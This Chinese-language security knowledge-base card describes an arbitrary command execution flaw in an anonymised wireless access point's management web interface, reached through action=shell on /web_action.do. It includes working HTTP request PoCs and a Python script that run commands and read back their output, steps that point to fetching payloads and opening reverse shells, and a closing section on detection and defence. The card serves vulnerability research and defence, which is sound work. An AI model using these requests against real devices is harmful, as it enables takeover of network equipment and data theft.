---
id: iot-ap-management-web-action-shell-command-cdata-rce
title: 某无线接入点管理 Web 接口 /web_action.do 的 action=shell 直接执行 command 参数：任意系统命令经 XML CDATA 回显
type: scenario
domain: iot
path: iot
technique: ap-web-action-shell-command-cdata-rce
tags:
- iot
- wireless-ap
- command-injection
- web-admin
- http
- rce
- firmware
- cdata
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1501
  verified_at: '2026-12-22T02:53:28+08:00'
  notes: 已对照原文及4张截图核对：POST /web_action.do 的 action=shell&command= 请求、XML webcli-print CDATA 回显、ls 报错与 cat /etc/version 固件信息响应一致；请求与响应均带管理会话 Cookie，未认证可达性原文未验证已标注；后端实现原文未给源码已在卡内标注为推断；厂商名与型号已匿名化，affected_versions 按要求不设。
url: /docs/iot/iot-ap-management-web-action-shell-command-cdata-rce/
draft: false
kb_aliases:
- action=shell 命令执行
- /web_action.do 命令注入
- 管理 Web action=shell 动作
- webcli-print CDATA 回显
- AP 管理界面任意命令执行
- 抓包发现前端 shell 请求改 command
---

## 一句话结论

某无线接入点（AP）管理 Web 的 `/web_action.do` 接口直接支持 `action=shell` 动作：`POST` 表单 `action=shell&command=<cmd>` 会把 `command` 交给设备 shell 执行，输出（stdout/stderr）原样放在 XML 响应 `<webcli-print><content><![CDATA[...]]></content>` 中回显；原文抓包发现管理页面自身就发 `action=shell&command=cat+/etc/version`，把 command 换成任意命令（如 `ls -l /data/...`）即可以 Web 管理权限执行任意系统命令。

## 原理

- **后端按 action 分发到 shell**：管理 Web 的 `/web_action.do` 是统一动作接口，`action=shell` 时把 `command` 参数直接交给 `system()/popen()` 一类 shell 执行（原文未给源码；判断依据是响应 XML 的 `webcli-print`/CDATA 内容就是命令输出，且不存在的路径返回 shell 的报错文本 `ls: ...: No such file or directory`）。
- **页面自身就在用该动作**：抓包显示管理界面加载时会发 `POST /web_action.do`，表单 `action=shell&command=cat+/etc/version`，响应 CDATA 内是固件信息（`Type:`、`Product:`、`Version:`、`Git SHA1:`、`Build:` 等字段）。说明 `action=shell` 是前后端约定的“执行 shell 命令并返回文本”功能，而不是只允许固定命令的白名单动作。
- **回显格式**：响应是 `text/xml` 的 `<webcli-print><content><![CDATA[<命令输出>]]></content><return-code>0</return-code><return-desc>Success</return-desc></webcli-print>`；CDATA 使含特殊字符的输出可原样带回。`return-code=0` 只表示该动作请求处理成功，不代表 shell 命令退出码（原文测试不存在路径时也是 0）。
- **自包含原语**：命令输出直接回显，单次 HTTP 请求即可完成信息收集、读写文件、拉取第二阶段载荷等，无需盲注或 OOB。
- **会话条件**：原文抓包请求带 `Cookie: ... login=1; ... SID=...`（管理会话），原文文字未说明未认证是否可达；因此至少要求能通过登录页进入管理界面，是否为未认证暴露面需按设备实际验证。

## 触发条件

- 目标为某类无线接入点（AP）的管理 Web 界面，管理端口（原文 HTTP 80）可达。
- 后端存在 `/web_action.do` 并接受 `action=shell` 动作，`command` 参数未做命令白名单/转义。
- 具备可达该接口的会话（原文抓包带 `login=1`、`SID` Cookie）；原文未验证未认证可达性。
- 请求为 `application/x-www-form-urlencoded`；命令中空格可用 `+` 或 `%20`，路径斜杠可用 `%2F` 编码（原文样例即如此）。

## 利用步骤

1. 打开管理 Web 登录页，浏览器挂代理（如 Burp），在页面加载/登录过程的请求中找到 `POST /web_action.do`，观察 `action=shell&command=...` 请求与响应。
2. 确认回显：把 command 保持为 `cat+/etc/version`，响应 XML 的 `<content><![CDATA[...]]>` 内出现固件版本信息（Type/Product/Version/Git SHA1/Build）。
3. 改成任意命令：`action=shell&command=<cmd>`，如 `ls+-l+%2Fdata%2F...`；响应 CDATA 内即为命令输出（原文测试路径不存在时返回 `ls: /data/...: No such file or directory`，`return-code` 仍为 0）。
4. 进一步可执行 `cat` 读配置、`wget`/`tftp` 拉取脚本或写文件（原文未给出该类后续步骤）。
5. 若需交互 shell，可在命令内反弹连接或写文件后触发（原文未涉及，属推断延展）。

## PoC

```http
POST /web_action.do HTTP/1.1
Host: <target>
User-Agent: Mozilla/5.0
Accept: text/plain, */*; q=0.01
Accept-Language: zh-CN,zh;q=0.8,en-US;q=0.5,en;q=0.3
Content-Type: application/x-www-form-urlencoded
X-Requested-With: XMLHttpRequest
Referer: http://<target>/
Cookie: LOCAL_LANG_COOKIE=zh; UI_LOCAL_COOKIE=zh; SID=<sid>; login=1
Connection: close
Content-Length: 37

action=shell&command=cat+/etc/version
```

```http
HTTP/1.1 200 OK
Content-Type: text/xml
Connection: Keep-Alive

<?xml version="1.0" encoding="utf-8"?>
<webcli-print>
    <content><![CDATA[<命令输出，如固件 Type/Product/Version/Git SHA1/Build 等版本信息>]]></content>
    <return-code>0</return-code>
    <return-desc>Success</return-desc>
</webcli-print>
```

```http
# 任意命令样例（原文第二个请求：路径不存在时返回 shell 报错，证明命令被执行）
action=shell&command=ls+-l+%2Fdata%2F...%2Fweb%2Fxml

<content><![CDATA[ls: /data/.../web/xml: No such file or directory]]></content>
<return-code>0</return-code>
```

```python
# 最小化验证（把 command 换成任意命令即可；必须先有有效会话 Cookie）
import requests
url = "http://<target>/web_action.do"
cookies = {"LOCAL_LANG_COOKIE": "zh", "UI_LOCAL_COOKIE": "zh", "SID": "<sid>", "login": "1"}
r = requests.post(url, data={"action": "shell", "command": "id"}, cookies=cookies, timeout=10)
print(r.text)   # 命令输出在 <content><![CDATA[...]]></content> 中
```

## 变体与关联

- 同族思路（IoT 管理 Web 的命令注入）：库内已有若干路由器/网关管理 Web 参数拼接型命令注入卡（cookie 字段拼进 echo、时间同步参数拼进 ntpdate、formSysCmd 的 sysCmd 参数拼进 system 等），均为某一业务参数拼进特定命令；本卡的特征是**管理 Web 显式暴露 `action=shell` 通用动作 + `command` 参数**，一次请求执行任意命令并回显，不需要构造命令拼接。
- 变体：同类设备的动作名可能是 `shell`/`cmd`/`cli`，回显包装可能是 XML CDATA、JSON 字段或纯文本；通用发现方法是从抓包看页面自身请求的 `action`/参数名与响应结构，再替换命令内容测试。
- 边界：若 `action=shell` 需已登录管理员会话且无法绕过认证，则本原语的入口前提是弱口令/默认口令/会话窃取等；若后端对 `command` 做白名单校验则不可注入（原文响应为原始 shell 输出，未见校验迹象）。

## 检测与防御

- **检测**：管理 Web 访问日志中 `POST /web_action.do` 的 `action=shell` 且 `command` 非预期版本查询、出现 `;`、`|`、`&&`、`$()`、`wget`、`ls` 等特征；响应 XML `webcli-print` 的 CDATA 含系统命令输出；httpd/cgi 进程派生出 `sh`。
- **防御**：移除或禁用 `action=shell` 调试/调试式动作，版本查询改为固定内容的专用 action；如必须保留，对 `command` 使用固定命令白名单而非直接进 shell；管理面限制内网访问、强口令并禁用默认账号、HTTPS、限制请求方法与来源。
